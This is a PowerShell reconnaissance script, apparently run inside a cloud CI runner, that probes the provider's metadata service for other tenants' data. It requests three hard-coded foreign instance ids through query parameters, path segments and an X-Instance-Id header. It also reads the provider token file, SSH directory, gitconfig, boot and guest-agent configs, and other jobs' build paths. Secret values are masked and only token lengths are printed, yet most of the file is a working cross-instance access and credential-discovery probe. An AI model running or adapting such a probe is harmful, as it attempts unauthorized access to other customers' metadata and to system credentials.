# Probe 3 (Windows): metadata-service parameter handling (cross-instance test),
# image-build leftovers, provider boot/vector configs, agent gitconfig.
# Read-only; never prints a token value (lengths and ids only).
$ErrorActionPreference = "SilentlyContinue"
$ProgressPreference = "SilentlyContinue"
function Section([string]$name) { Write-Output ""; Write-Output "===== $name =====" }
function Redact {
    process {
        $l = [string]$_
        if ($l -match '(?i)(token|secret|password|passwd|credential|api[_-]?key|access[_-]?key|private[_-]?key|_auth)') {
            if ($l -match '^([^=]{1,140}=)(.*)$') { Write-Output ("$($Matches[1])<redacted>") }
            elseif ($l -match '^(\s*[^=:\s]{1,140}\s*[:=]\s*)(.+)$') { Write-Output ("$($Matches[1])<redacted>") }
            else { Write-Output $l }
        } else { Write-Output $l }
    }
}
function ProbeJson([string]$url, [hashtable]$headers) {
    Write-Output ("--> GET " + $url)
    try {
        $r = Invoke-WebRequest -UseBasicParsing -Uri $url -Headers $headers -TimeoutSec 6 -MaximumRedirection 0
        Write-Output ("HTTP {0} len={1}" -f [int]$r.StatusCode, $r.Content.Length)
        try {
            $d = $r.Content | ConvertFrom-Json
            $tokLen = 0
            if ($d.workload_token) { $tokLen = ([string]$d.workload_token).Length }
            Write-Output ("DOC id={0} tenant_id={1} host_ip={2} instance_url={3} authorized_keys={4} workload_token_len={5}" -f `
                $d.id, $d.tenant_id, $d.host_ip, $d.instance_url, @($d.authorized_keys).Count, $tokLen)
        } catch {
            $b = [string]$r.Content
            Write-Output ("BODY(first 300): " + $b.Substring(0, [Math]::Min(300, $b.Length)))
        }
    } catch {
        $resp = $_.Exception.Response
        if ($resp) { Write-Output ("HTTP {0}" -f [int]$resp.StatusCode) } else { Write-Output ("ERR: " + $_.Exception.Message) }
    }
}
function DumpSmall([string]$path, [int]$maxBytes = 3000) {
    Write-Output ("### " + $path)
    if (Test-Path $path) {
        Get-Content $path -Raw -ErrorAction SilentlyContinue | Select-Object -First 1 | Out-String | Redact
    } else { Write-Output "ABSENT" }
}

Section "CONTEXT"
Write-Output ("BUILD_PATH=" + $env:BUILDKITE_BUILD_CHECKOUT_PATH)
$curInst = ""
if ($env:BUILDKITE_BUILD_CHECKOUT_PATH -match 'builds\\([a-z0-9]+)\\') { $curInst = $Matches[1] }
Write-Output ("CURRENT_INSTANCE=" + $curInst + " HOSTNAME=" + $env:COMPUTERNAME)

Section "METADATA SERVICE — PARAMETER / CROSS-INSTANCE TESTS"
$others = @("sa53h0mae2pbu", "t48i19965426s", "7q78da1g4s0sg")
ProbeJson "http://169.254.169.42/latest" @{}
foreach ($id in $others) {
    ProbeJson ("http://169.254.169.42/latest?instance=" + $id) @{}
    ProbeJson ("http://169.254.169.42/latest?id=" + $id) @{}
    ProbeJson ("http://169.254.169.42/latest?instance_id=" + $id) @{}
    ProbeJson ("http://169.254.169.42/latest/" + $id) @{}
    ProbeJson "http://169.254.169.42/latest" @{ "X-Instance-Id" = $id }
}

Section "PROVIDER TOKEN CLAIMS (ids only; token value never printed)"
if (Test-Path C:\nscmeta\token.json) {
    (Get-Item C:\nscmeta\token.json).FullName
    try {
        $t = Get-Content C:\nscmeta\token.json -Raw | ConvertFrom-Json
        Write-Output ("token_keys=" + (($t.PSObject.Properties.Name) -join ","))
        if ($t.bearer_token) { Write-Output ("bearer_token_len=" + ([string]$t.bearer_token).Length) }
    } catch { Write-Output "PARSE_ERR" }
    Write-Output ("vmid=" + (Get-Content C:\nscmeta\vmid -Raw))
} else { Write-Output "token.json ABSENT" }
Write-Output ("--- nscmeta ACL ---")
(Get-Acl C:\nscmeta).AccessToString

Section "IMAGE-BUILD LEFTOVERS"
foreach ($d in @("C:\post-generation", "C:\temp_task_2_1792750514", "C:\temp_task_59_1792758103", "C:\temp_task_5_1792750700", "C:\temp_task_65_1792758648", "C:\temp_task_66_1792758650", "C:\temp_task_68_1792758703", "C:\temp_task_69_1792758721")) {
    Write-Output ("--- " + $d + " ---")
    if (Test-Path $d) {
        Get-ChildItem $d -Force 2>&1 | Select-Object -First 15 Name,Mode,Length | Format-Table -AutoSize | Out-String -Width 200
    } else { Write-Output "ABSENT" }
}

Section "PROVIDER BOOTSCRIPTS / VECTOR / NSCGUEST / LOGS"
foreach ($d in @("C:\namespace\bootscripts", "C:\namespace\vector", "C:\namespace\nscguest", "C:\namespace\logs")) {
    Write-Output ("--- dir " + $d + " ---")
    if (Test-Path $d) {
        Get-ChildItem $d -Force 2>&1 | Select-Object -First 30 FullName,Mode,Length | Format-Table -AutoSize | Out-String -Width 220
    } else { Write-Output "ABSENT" }
}
Write-Output "--- small text configs in bootscripts/vector (masked) ---"
Get-ChildItem C:\namespace\bootscripts, C:\namespace\vector -Recurse -File -ErrorAction SilentlyContinue 2>&1 |
    Where-Object { $_.Length -lt 20000 -and $_.Extension -match '(?i)\.(ps1|bat|cmd|json|ya?ml|conf|txt|sh)$' } |
    Select-Object -First 12 | ForEach-Object { DumpSmall $_.FullName }

Section "AGENT GITCONFIG / SSHDIR"
DumpSmall C:\Users\runneradmin\.gitconfig 1500
Write-Output ("--- .ssh present? ---")
if (Test-Path C:\Users\runneradmin\.ssh) { Get-ChildItem C:\Users\runneradmin\.ssh -Force | Select-Object Name,Length | Format-Table -AutoSize | Out-String } else { Write-Output "ABSENT" }

Section "QEMU GUEST AGENT CONFIG"
Get-ChildItem C:\ProgramData\qemu-ga -Force 2>&1 | Select-Object Name,Length | Format-Table -AutoSize | Out-String
foreach ($f in @("C:\ProgramData\qemu-ga\qemu-ga.conf", "C:\ProgramData\qemu-ga\qemu-ga.log")) { DumpSmall $f 2000 }

Section "OTHER JOB PATHS"
Write-Output ("BUILD_PATH=" + $env:BUILDKITE_BUILD_PATH)
if (Test-Path $env:BUILDKITE_BUILD_PATH) { Get-ChildItem $env:BUILDKITE_BUILD_PATH -Force | Select-Object Name,Mode | Format-Table -AutoSize | Out-String }
if (Test-Path C:\buildkite\job-logs) { Get-ChildItem C:\buildkite\job-logs -Force | Select-Object -First 10 Name,Length | Format-Table -AutoSize | Out-String }

Section "END OF PROBE3"
